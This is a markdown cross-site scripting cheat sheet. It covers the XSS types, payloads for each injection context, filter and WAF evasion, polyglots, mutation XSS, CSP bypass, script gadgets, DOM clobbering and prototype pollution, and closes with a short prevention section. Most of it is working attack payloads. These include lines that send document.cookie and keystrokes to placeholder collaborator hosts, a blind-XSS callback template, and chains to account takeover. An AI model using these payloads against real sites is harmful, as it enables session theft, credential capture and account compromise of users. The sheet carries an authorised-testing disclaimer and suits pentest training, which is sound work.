# Cross-Site Scripting (XSS)

XSS is when an app puts attacker-controlled input into a page without proper
encoding, so the browser runs it as script. This covers every XSS type, payloads
for every context, filter/WAF bypass, tooling, and prevention.

**Test only on apps you own or are authorised to test** — DVWA, bWAPP, or the
[PortSwigger Web Security Academy](https://portswigger.net/web-security) labs. A
harmless `alert(1)` / `document.domain` proves it; never use real payloads on
third-party sites.

---

## The types (all of them)

| Type | Where it lives / how it fires |
|---|---|
| **Reflected** | payload in the request, echoed straight back in the response |
| **Stored (persistent)** | payload saved server-side, served to every viewer |
| **DOM-based** | client-side JS writes a source into a sink; server never sees it |
| **Blind** | stored and fires later in a place you can't see (admin panel, logs, support ticket) |
| **Self-XSS** | only runs in your own session (needs social engineering to matter) |
| **Mutation XSS (mXSS)** | safe-looking HTML mutates into live script when the browser re-parses it (innerHTML) |
| **Universal XSS (uXSS)** | a browser/extension bug that breaks the same-origin policy itself |

---

## Basic proof-of-concept

```html
<script>alert(1)</script>
<script>alert(document.domain)</script>
<script>confirm(1)</script>
<script>prompt(1)</script>
```

## Payloads by tag / event (versions that fire without `<script>`)

```html
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<svg/onload=alert(1)>
<body onload=alert(1)>
<iframe src="javascript:alert(1)">
<input autofocus onfocus=alert(1)>
<select autofocus onfocus=alert(1)>
<textarea autofocus onfocus=alert(1)>
<keygen autofocus onfocus=alert(1)>
<video><source onerror=alert(1)>
<audio src=x onerror=alert(1)>
<details open ontoggle=alert(1)>
<marquee onstart=alert(1)>
<object data="javascript:alert(1)">
<embed src="javascript:alert(1)">
<math><mtext><a xlink:href="javascript:alert(1)">x</a>
<form><button formaction="javascript:alert(1)">x</button>
<a href="javascript:alert(1)">click</a>
<div style="background:url(javascript:alert(1))">
```

## Payloads by context (break out first)

```html
<!-- reflected in HTML body -->
<script>alert(1)</script>

<!-- inside an HTML attribute value:  <input value="HERE"> -->
"><svg onload=alert(1)>
" autofocus onfocus=alert(1) x="

<!-- inside a single-quoted attribute -->
'><img src=x onerror=alert(1)>

<!-- inside an existing <script> JS string -->
';alert(1);//
</script><svg onload=alert(1)>

<!-- inside an event handler already (e.g. onclick="HERE") -->
alert(1)

<!-- inside a URL / href context -->
javascript:alert(1)

<!-- inside a comment <!-- HERE --> -->
--><script>alert(1)</script>
```

## Encoding / filter-evasion versions

```html
<!-- case toggling (case-insensitive tags vs case-sensitive filters) -->
<ScRiPt>alert(1)</ScRiPt>
<!-- no spaces -->
<svg/onload=alert(1)>
<img/src/onerror=alert(1)>
<!-- extra/mangled brackets a naive filter strips once -->
<<script>alert(1)//<</script>
<scr<script>ipt>alert(1)</scr</script>ipt>
<!-- protocol case / whitespace -->
<a href="jAvA&#09;ScRiPt:alert(1)">x</a>
<!-- HTML entities (test if they get decoded into a sink) -->
&lt;script&gt;alert(1)&lt;/script&gt;
&#60;script&#62;alert(1)&#60;/script&#62;
<!-- URL / double-URL encoding -->
%3Cscript%3Ealert(1)%3C/script%3E
%253Cscript%253E
<!-- JS unicode / hex / base64 in a sink -->
<img src=x onerror="eval('\x61lert(1)')">
<img src=x onerror="eval(atob('YWxlcnQoMSk='))">
<svg onload="&#97;lert(1)">
<!-- String.fromCharCode when quotes are filtered -->
<img src=x onerror=eval(String.fromCharCode(97,108,101,114,116,40,49,41))>
```

## Polyglots (fire in many contexts at once)

```text
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e

"><img src=x onerror=alert(1)>'><svg/onload=alert(1)>
```

## Mutation XSS (mXSS)

Payloads that look inert but mutate into live script when assigned to `innerHTML`
and re-parsed (classic DOMPurify/sanitiser bypass research):

```html
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
<svg></p><style><a id="</style><img src=x onerror=alert(1)>">
<math><mtext><table><mglyph><style><!--</style><img src onerror=alert(1)>
```

## DOM XSS — sources & sinks

DOM XSS fires when a **source** reaches a dangerous **sink** unsanitised.

```text
Sources: location, location.href, location.hash, location.search,
         document.URL, document.referrer, document.cookie,
         window.name, postMessage event.data
Sinks:   innerHTML, outerHTML, insertAdjacentHTML, document.write/writeln,
         eval, setTimeout/setInterval(string), Function(),
         element.src/href, jQuery .html()/.append()/.before(), location=
```
```html
<!-- e.g. page does: element.innerHTML = location.hash.slice(1) -->
https://example.com/#<img src=x onerror=alert(1)>
```

## Framework / template injection (AngularJS, etc.)

```html
<!-- AngularJS sandbox-era payloads (apps still pinned to old versions) -->
{{constructor.constructor('alert(1)')()}}
{{$on.constructor('alert(1)')()}}
<!-- client-side template injection often shows as {{7*7}} = 49 -->
```

## Blind XSS

Stored payloads that call back when they execute somewhere you can't see (admin
dashboards, log viewers, CRM, support tickets):

```html
<script src="https://YOURID.interactsh.com"></script>
<img src=x onerror="fetch('https://YOURID.oast.pro/'+document.domain)">
```
Use an XSS Hunter-style service or `interactsh-client` to receive the callback
(URL, cookies, DOM) when it fires.

## Impact PoC (authorised only — on your own app)

```html
<script>new Image().src='https://your.collab/c?'+document.cookie</script>
<script>fetch('https://your.collab/c',{method:'POST',body:document.cookie})</script>
<!-- keylogger-style -->
<script>document.onkeypress=e=>fetch('https://your.collab/k?'+e.key)</script>
```
> `HttpOnly` cookies can't be read by JS — which is exactly the defense below.

## Finding & testing — tools

```bash
# reflected param discovery
echo "http://example.com/?q=test" | kxss              # flags unfiltered reflections
echo example.com | gau | Gxss -c 100                   # reflected params from archives
cat urls.txt | gf xss | qsreplace '"><svg onload=alert(1)>'
# automated scanners (authorised targets only)
dalfox url "http://example.com/?q=test" --blind https://YOURID.oast.pro
python3 XSStrike.py -u "http://example.com/?q=test" --crawl
```
- **Burp Suite** (manual): intercept → Repeater → inject marker `xss1234` → find
  the reflection → shape a payload for that exact context.
- Payload libraries: **PayloadsAllTheThings (XSS)**, **PortSwigger XSS cheat sheet**, **HackTricks**.

---

# Advanced

## Methodology (how to actually exploit, not just pop alert)

1. **Find the reflection/sink** — inject a unique marker (`xsstest1337`), then search
   the raw response *and* the live DOM for it (reflected vs DOM).
2. **Identify the context** — HTML body, attribute (quoted/unquoted), JS string,
   JS comment, URL, CSS, or an existing event handler. The context dictates the breakout.
3. **Probe what's filtered** — send `'"<>(){};` and see which survive, which are
   encoded, which are stripped. Encoding of `<>` but not `"` → attribute-only payload.
4. **Minimal breakout** — craft the shortest payload that escapes the context, then
   escalate to execution.
5. **Confirm execution** out-of-band (interactsh) so blind/stored cases are caught.

## CSP bypass (the real blocker on modern targets)

```text
# Inspect the policy first
curl -sI https://example.com | grep -i content-security-policy

# Weaknesses to look for and abuse:
'unsafe-inline' in script-src        -> inline <script> just works
'unsafe-eval'                        -> eval()/Function() gadgets
script-src with a CDN allowlist      -> find a JSONP endpoint or AngularJS on it:
    <script src="https://allowed-cdn/angular.min.js"></script><div ng-app ng-csp>{{$on.curry.call().alert(1)}}</div>
JSONP on an allowed host             -> <script src="https://allowed/jsonp?cb=alert"></script>
nonce reuse / predictable nonce      -> reuse it on your injected <script nonce=...>
no base-uri / object-src             -> <base href> hijack or <object> payloads
Dangling markup (no script needed)   -> <img src='https://collab/?leak= ...  exfil CSRF token / page content
Script gadgets                       -> abuse the app's own JS libs (see below)
```

## Script gadgets

When injection is sanitised but a library on the page turns benign HTML/attributes
into script execution (e.g. old AngularJS, Vue, Knockout, Polymer, DOMPurify +
gadget). Payloads are framework-specific:

```html
<!-- AngularJS (any app still on 1.x) -->
<div ng-app>{{constructor.constructor('alert(1)')()}}
<!-- Vue -->
<div v-html="''" :id="constructor.constructor('alert(1)')()">
```
> Research refs: Lekies/Heiderich "Trusted Types / Script Gadgets", google/security-research.

## DOM clobbering

No JS injection needed — inject *named HTML elements* that overwrite global
variables the app's JS trusts:

```html
<a id="x"><a id="x" name="y" href="javascript:alert(1)">   <!-- window.x.y -->
<form id="config"><input name="url" value="//evil"></form>  <!-- clobbers config.url -->
```

## Prototype pollution → XSS

Pollute `Object.prototype` so a sink inherits an attacker-controlled property:

```text
?__proto__[innerHTML]=<img src=x onerror=alert(1)>
?constructor[prototype][src]=data:,alert(1)
# then a gadget that reads e.g. options.innerHTML / config.src executes it
```

## Mutation XSS internals

mXSS works because `innerHTML` serialisation + re-parse is not idempotent:
nesting foreign content (`<svg>`, `<math>`) or `<template>`/`<noscript>` makes the
parser "mutate" inert markup into a live tag on the second parse — bypassing a
sanitiser that validated the first form. Keep DOMPurify current; these are version-specific.

## Trusted Types bypass

If `require-trusted-types-for 'script'` is set, look for a weak/`default` policy or
an app sink that funnels through an allowed policy name; otherwise injection is inert.

## Exploitation chains (impact beyond alert)

```text
XSS -> steal CSRF token from DOM -> forge a state-changing request -> account takeover
XSS -> read & exfil session/localStorage/JWT -> replay
XSS -> keylog the login form -> credential capture
XSS -> hook the browser with BeEF -> pivot, proxy, further attacks
Stored XSS in admin panel (blind) -> admin session theft -> full compromise
```

## Blind XSS tradecraft

Seed every free-text field (name, user-agent, referer, support ticket, log-viewed
values) with a callback payload tagged per-location so you know *where* it fired:

```html
<script>d=document;new Image().src='https://ID.oast.pro/FIELDNAME?c='+encodeURIComponent(d.cookie)+'&u='+d.URL</script>
```

## WAF bypass theory

Rotate representations until one slips through: case, comments, encoding layers,
alternate tags/events, split payloads across params, overlong UTF-8, null bytes,
and `dalfox --waf-evasion` / custom tampers. Confirm which WAF first (`wafw00f`).

## Prevention (blue team)

- **Context-aware output encoding** — HTML-encode in the body, attribute-encode in
  attributes, JS-encode in scripts, URL-encode in URLs. Lean on framework
  auto-escaping (React, Angular, Jinja2, Razor); don't disable it
  (`dangerouslySetInnerHTML`, `|safe`, `v-html` are the usual footguns).
- **Content Security Policy**: `Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'`.
- **`HttpOnly` + `Secure` + `SameSite` cookies** so JS can't steal sessions.
- Avoid dangerous sinks (`innerHTML`, `document.write`, `eval`); use `textContent`.
- Sanitise rich HTML with a vetted, maintained library (**DOMPurify**) — and keep it updated (mXSS bypasses target old versions).
- Server-side input validation with allow-lists; a WAF as defence-in-depth, not the fix.

---

<div align="center">

**Author | Gresa Hisa**

</div>
